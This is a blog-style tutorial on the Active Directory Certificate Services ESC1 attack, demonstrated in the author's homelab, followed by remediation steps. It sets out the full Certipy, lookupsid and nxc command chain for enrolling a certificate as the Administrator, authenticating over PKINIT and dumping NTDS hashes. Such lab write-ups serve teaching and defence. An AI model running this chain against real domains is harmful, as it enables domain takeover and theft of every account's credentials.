---
title: "ADCS Attack: ESC1"
pubDatetime: 2026-12-16T00:00:00Z
description: "This post follows the Homelab we setup earlier (Homelab 2), i'll be covering the ESC1 attack in detail , and for the practical example, we'll use our…"
category: "Active Directory Pentesting"
tags:
  - "Active Directory Pentesting"
  - "Active Directory"
  - "Homelab"
---
## Context : 

This post follows the Homelab we setup earlier (Homelab 2), i'll be covering the ESC1 attack in detail , and for the practical example, we'll use our homelab, the post is split into 4 sections, first a definition of the attack and the prerequisites for it, then a section for a practical attack and finally a remediation part.


## Definition : ESC1 :

**ESC1** is the simplest of the ADCS escalation paths, and the one worth understanding first , a couple of the other ESCs (like **ESC4** and **ESC6**) basically comes down to turning some templates into an ESC1. 

The whole thing comes down to one idea : 

- when you ask the CA for a certificate, the certificate ends up with an identity baked into it, a user it represents .

- Normally the CA decides that identity for you , it looks at who you are in AD and builds the certificate around that . But some templates are configured to let you , the requester, tell the CA who the certificate is for . That setting is called "Supply in the request" .

- The problem here is that if i can enroll in a template like that, i can request a certificate and just say "Make this one for the Administrator", and the CA will happily issue a cert that says I'm the Domain Admin . 

- From there we can take the certificate, authenticate with it over PKINIT , and get the TGT for the Administrator. 

That's the heart of ESC1 : **a template that lets a low privileged user request a certificate on behalf of anyone, including a Domain Admin .**

<img width="957" height="321" alt="image" src="https://github.com/user-attachments/assets/aff5605e-22ba-40c1-8503-672679f7eba7" />


## Prerequisites : 

Now for this attack to work , we first need few conditions, if one of these is missing , it won't work . 

- **Enrollee supplies subject :** the template lets us specify the identity (the SAN) ourselves , this is the "Supply in the request" setting and it's the core of the whole thing .

<img width="1119" height="417" alt="image" src="https://github.com/user-attachments/assets/bbdd3e24-80e5-458e-afb9-cf4a80c6f68e" />

- **A client authentication EKU :** the certificate has to be usable for authentication . Client Authentication, Smart Card Logon, PKINIT Client Auth or Any Purpose all do the job .

<img width="959" height="600" alt="image" src="https://github.com/user-attachments/assets/662d1539-9c3b-4722-ba46-5b0373abb008" />

- **Low privileged enrollment rights :** a group we're part of, like Domain Users or Authenticated Users, is allowed to enroll . No point if only admins can request it .

<img width="899" height="648" alt="image" src="https://github.com/user-attachments/assets/18ea92a2-c449-4d72-8111-187698b0ba9c" />

- **No manager approval :** the request gets issued immediately, nobody has to click "approve" .

- **No authorized signatures :** the template doesn't require us to co-sign the request with another certificate .

<img width="941" height="639" alt="image" src="https://github.com/user-attachments/assets/ff224d87-63ba-4a31-a958-7df9eb9fc9f2" />

In our homelab , we already created a template called Vuln_template that has all of the prerequisites for an ESC1 . 


## Attack Section : 

With valid creds , we can use Certipy to check for the ADCS vulns : 

```bash
certipy find -u 'test' -p 'Password@123' -dc-ip 10.10.10.10 -vulnerable
```

<img width="1616" height="565" alt="image" src="https://github.com/user-attachments/assets/6c69f5ee-f9dc-42bb-b417-e2cfe8c1894c" />

Checking the Output : 

<img width="1494" height="1064" alt="image" src="https://github.com/user-attachments/assets/453b0012-5886-4cdd-bf5f-333bc95c3559" />

We see that we got an ESC1 . 

Now whenever we have an ESC, we can always follow the certipy wiki on how to abuse each one of them : 

```bash
https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation
```

Now for our attack , first we need the Administrator SID , since we need to specify it when requesting the Cert on behalf of him . Either use nxc or lookupsid.py . 

```bash
lookupsid.py '2sec.local/test:Password@123'@10.10.10.10 | grep -i Administ
```

<img width="1746" height="613" alt="image" src="https://github.com/user-attachments/assets/35f5bdee-0d7d-417e-9691-1ce05f13d317" />

Now that we got the SID of the Domain and the RID of the Administrator account, we should just append the RID of the user to the SID of the domain, to get that user's SID : 

```bash
S-1-5-21-1652935936-3871889320-3975846960-500
```

Now we'll request the cert using certipy :

```bash
certipy req \
-u 'test' -p 'Password@123' \
-dc-ip '10.10.10.10' -target CA01.2sec.local \
-ca '2SEC-Root-CA' -template 'Vuln_Template' \
-upn 'administrateur@2sec.local' -sid 'S-1-5-21-1652935936-3871889320-3975846960-500'
```

<img width="1194" height="390" alt="image" src="https://github.com/user-attachments/assets/9561bafc-2e9d-4a24-bba9-79418bc74bd7" />

*One thing to note :* the -target has to be the CA host (CA01) , not the DC . The CA service runs on CA01, so pointing this at DC01 just gives you an RPC endpoint error .

And the CA should offer us the cert that we can use to authenticate with via PKINIT. 

```bash
certipy auth -pfx 'administrateur.pfx' -dc-ip 10.10.10.10
```

<img width="1532" height="386" alt="image" src="https://github.com/user-attachments/assets/55528f7e-5795-4746-9206-fcf006113a5a" />

With the NT Hash, we're able to dump the NTDS : 

```bash
nxc smb 10.10.10.10 -u 'Administrateur' -H e72bd0c8995c3e9a7c9d4bf01188beca --ntds
```

<img width="1912" height="622" alt="image" src="https://github.com/user-attachments/assets/fb299871-cc75-4c58-bbbb-0eb2a3f16768" />

That's it :) 


## Remediation : 

The remediation for ESC1 is pretty easy tbf , we just make sure we don't check the **"Supply in the request"**,Take that away and ESC1 is dead on the spot .

In **certtmpl.msc** , open the template --> Subject Name tab , and switch it back to **"Build from this Active Directory information"** .

<img width="1124" height="695" alt="image" src="https://github.com/user-attachments/assets/83fdc644-c7fb-4ef7-afd1-6b7cdb186ae0" />

Now the CA builds the identity from the requester's own AD account , so a plain user can only ever get a cert for themselves . They can't claim to be Administrator anymore , the one thing that made the attack work is gone .

That's really the core of it . But since most real templates genuinely need "Supply in the request" for a reason (web servers , custom enrollment , etc) , here's how to keep it safe when you can't just turn it off :

- **Require manager approval** : template --> Issuance Requirements tab --> tick "CA certificate manager approval" . Now every request sits in a pending queue until an admin approves it , so an attacker's "make me Administrator" request just sits there waiting to get denied .

- **Lock down who can enroll** : template --> Security tab . Remove Authenticated Users / Domain Users and scope Enroll to a specific, small group that actually needs it . ESC1 needs a low priv principal to enroll , take that away and the attack surface shrinks hard .

- **Strip the client auth EKU** :  if the cert doesn't need to authenticate . No Client Authentication / Smart Card Logon EKU means the issued cert can't be used to log in , even if someone sneaks a bad subject in .

Now if we try to perform the same attack after the remediation (**"Build from this Active Directory information"**)

<img width="1275" height="399" alt="image" src="https://github.com/user-attachments/assets/f0bf8dcf-72d2-4be6-b693-0bb1c6bf5371" />

We see that we're getting a pfx cert but only for the user that requested the cert, not the DA user. 

That's all for this one :) 


